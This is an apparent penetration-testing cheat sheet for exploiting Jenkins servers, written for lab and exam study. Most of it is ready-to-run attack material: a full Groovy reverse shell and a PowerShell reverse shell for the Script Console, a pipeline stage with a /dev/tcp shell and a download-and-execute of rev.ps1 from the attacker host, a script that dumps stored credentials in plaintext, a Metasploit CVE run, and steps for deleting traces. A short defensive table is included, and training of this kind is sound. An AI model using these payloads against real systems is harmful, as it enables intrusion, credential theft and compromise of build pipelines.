---


> [!TLDR]
> **WHEN:** Targeting internal development infrastructure, CI/CD pipelines, or exposed Jenkins instances (ports 8080, 8443, 5000).
>
> **FLOW:** ENUMERATE → CHECK ANONYMOUS/DEFAULT CREDS → ACCESS SCRIPT CONSOLE → EXECUTE GROOVY PAYLOAD → RCE
>
> **PRIMARY CHECKS:** `/script`, `/manage`, `admin:admin`, Groovy reverse shells, Pipeline injection
>
> **GOAL:** Achieve immediate `SYSTEM`/`root` Remote Code Execution (RCE), harvest deployment credentials, or pivot through Jenkins build agents.

---

# 🎩 Jenkins
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

## 🎯 OBJECTIVE

Exploit Jenkins automation servers to compromise the software supply chain and underlying infrastructure. Jenkins frequently runs with the highest system privileges to facilitate builds and deployments, making the Script Console and pipeline configurations prime targets for immediate, high-impact RCE.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive port and service scanning
nmap -sV -sC -p 8080,8443,5000,50000 172.16.5.25

# Jenkins-specific Nmap scripts
nmap --script http-enum -p 8080 172.16.5.25
```

## Manual

### Fingerprinting & Version Detection

```bash
# Method 1: REST API (Most Reliable, often unauthenticated)
curl -s -k "http://172.16.5.25:8080/api/json" | jq -r '.version'

# Method 2: Login Page Analysis
curl -s "http://172.16.5.25:8080/login" | grep -oP 'Jenkins ver\. \K[0-9.]+'

# Method 3: System Info (Requires Auth)
curl -s -k -u "admin:admin" "http://172.16.5.25:8080/systemInfo" | grep -i "Jenkins version"
```

> [!CHECK]  
> **Look for:**
> - `200 OK` on `/script` or `/manage` without authentication (Critical finding).
> - Default credentials: `admin:admin`, `jenkins:jenkins`, `admin:password`.
> - Exposed build artifacts or console output containing hardcoded secrets.

---

# 🧭 02 — DECISION TREE

```text
                     JENKINS IDENTIFIED
                          │
                          ▼
                 Check Authentication State
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
   Anonymous    Default     Strong Auth
   Access       Creds       (Requires Enum)
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Gain Access to Web Interface
              │
              ▼
        Is Script Console (/script) Accessible?
              │           │
             YES          NO
              │           │
              ▼           ▼
        Execute Groovy   Manipulate Pipelines
        Reverse Shell    (Inject malicious stage)
              │           │
              ▼           ▼
        SYSTEM/root RCE  Agent/Slave Compromise
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Script Console RCE (Primary)

> [!WHEN]  
> You have access to the Jenkins Script Console (`/script`), either anonymously or via compromised credentials.

### EXPLOIT (Linux Reverse Shell)
```groovy
// Paste this into the Script Console and click "Run"
String host="10.10.14.15";
int port=4444;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(), pe=p.getErrorStream(), si=s.getInputStream();
OutputStream po=p.getOutputStream(), so=s.getOutputStream();
while(!s.isClosed()){
    while(pi.available()>0) so.write(pi.read());
    while(pe.available()>0) so.write(pe.read());
    while(si.available()>0) po.write(si.read());
    so.flush(); po.flush();
    Thread.sleep(50);
    try { p.exitValue(); break; } catch (Exception e){}
}
p.destroy(); s.close();
```

### EXPLOIT (Windows PowerShell Reverse Shell)
```groovy
String cmd = "powershell -nop -w hidden -c \"\$client = New-Object System.Net.Sockets.TCPClient('10.10.14.15',4444);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> ';\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()\"";
cmd.execute();
```

---

## Attack Vector 2 — Pipeline Manipulation

> [!WHEN]  
> Script Console is restricted, but you have `Job/Build` or `Job/Configure` permissions.

### EXPLOIT
1. Create a new **Pipeline** job or edit an existing one.
2. In the **Pipeline** script section, inject a malicious stage:
   ```groovy
   pipeline {
       agent any
       stages {
           stage('Exploit') {
               steps {
                   sh 'bash -i >& /dev/tcp/10.10.14.15/4444 0>&1'
                   // For Windows agents:
                   // bat 'powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\'http://10.10.14.15/rev.ps1\')"'
               }
           }
       }
   }
   ```
3. Save and click **Build Now**. The build agent will execute the payload.

---

## Attack Vector 3 — Credential Harvesting

> [!WHEN]  
> You have Script Console access and want to dump stored secrets before triggering noisy RCE.

### EXPLOIT
```groovy
// Dump all stored Jenkins credentials
import jenkins.model.*
import com.cloudbees.plugins.credentials.*
import com.cloudbees.plugins.credentials.domains.*

def credentials = SystemCredentialsProvider.getInstance().getCredentials()
credentials.each { cred ->
    println "ID: ${cred.id}, Description: ${cred.description}"
    if (cred instanceof com.cloudbees.plugins.credentials.impl.UsernamePasswordCredentialsImpl) {
        println "  Username: ${cred.username}"
        println "  Password: ${cred.password}"
    }
}
```

---

## Attack Vector 4 — Known CVEs

> [!WHEN]  
> Authentication is strict, but the version is vulnerable to pre-auth RCE.

### EXPLOIT (CVE-2018-1999002 / CVE-2019-1003000)
*Affects Jenkins ≤ 2.137. Combines dynamic routing bypass with sandbox escape.*
```bash
# Use Metasploit or specialized PoC scripts
msfconsole -q
use exploit/multi/http/jenkins_metaprogramming
set RHOSTS 172.16.5.25
set RPORT 8080
run
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify shell context (Linux)
whoami
# Expected: root or jenkins

# Verify shell context (Windows)
whoami /all
# Expected: nt authority\system

# HTB Academy Lab Specific: Read the flag
cat /var/lib/jenkins3/flag.txt
# Expected: [FLAG_CONTENT]
```

> [!SUCCESS]  
> Command execution is confirmed with high privileges, or sensitive credentials are successfully dumped from the Jenkins store.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Jenkins logs all build outputs and Script Console executions. Operational security requires thorough cleanup.

### Action
```groovy
// If you created a malicious pipeline job, delete it via Script Console:
Jenkins.instance.getItem("malicious-job-name").delete()
Jenkins.instance.save()

// Clear build history for the job (if applicable)
// Navigate to the job → Build History → Delete builds
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
JENKINS EXPLOITATION CHAIN
│
├── 1. Enumerate: Nmap (8080/8443), check /api/json for version
├── 2. Authenticate: Test admin:admin or check for anonymous /script access
├── 3. Execute: Paste Groovy reverse shell into /script console
├── 4. Alternative: Inject malicious 'sh' or 'bat' command into Pipeline job
├── 5. Verify: Catch reverse shell, check privileges (root/SYSTEM)
└── 6. Cleanup: Delete malicious jobs, clear build logs
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Version Check | `curl -s http://IP:8080/api/json \| jq -r '.version'` |
| Default Creds | `admin:admin`, `jenkins:jenkins` |
| Script Console URL | `http://IP:8080/script` |
| Linux Groovy Shell | `String cmd="/bin/bash"; Process p=new ProcessBuilder(cmd)...` *(see full payload above)* |
| Windows Groovy Shell | `String cmd="powershell -nop..."; cmd.execute();` |
| Dump Credentials | `SystemCredentialsProvider.getInstance().getCredentials()` *(see full script above)* |
| HTB Lab Flag Path | `/var/lib/jenkins3/flag.txt` |
| Delete Malicious Job | `Jenkins.instance.getItem("job_name").delete()` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Script Console Abuse | Audit logs showing `Script Console` execution by non-admin users | Restrict `/script` access to a dedicated, highly monitored admin account; implement MFA. |
| Pipeline Injection | Unusual `sh` or `bat` steps in build logs; unexpected outbound network connections | Enforce strict Job configuration permissions; scan Jenkinsfiles for dangerous commands. |
| Credential Dumping | Bulk access to `/credentials/` API or Script Console execution | Use external secret managers (HashiCorp Vault, AWS Secrets Manager) instead of Jenkins native store. |
| Anonymous Access | Unauthenticated HTTP 200 responses to `/manage` or `/script` | Disable "Allow anonymous read access" in Global Security settings. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Jenkins is the crown jewel of the development environment.** It holds the keys to the kingdom: source code, production deployment credentials, and often, `root` or `SYSTEM` execution rights. The Script Console is essentially a built-in, authorized backdoor. If you can reach it, you own the server. Always check for anonymous access first—it is shockingly common in misconfigured enterprise environments.

> [!TLDR]  
> **1. Enumerate Version → 2. Test `admin:admin` / Anonymous → 3. Access `/script` → 4. Execute Groovy Shell → 5. Harvest Creds / Escalate → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

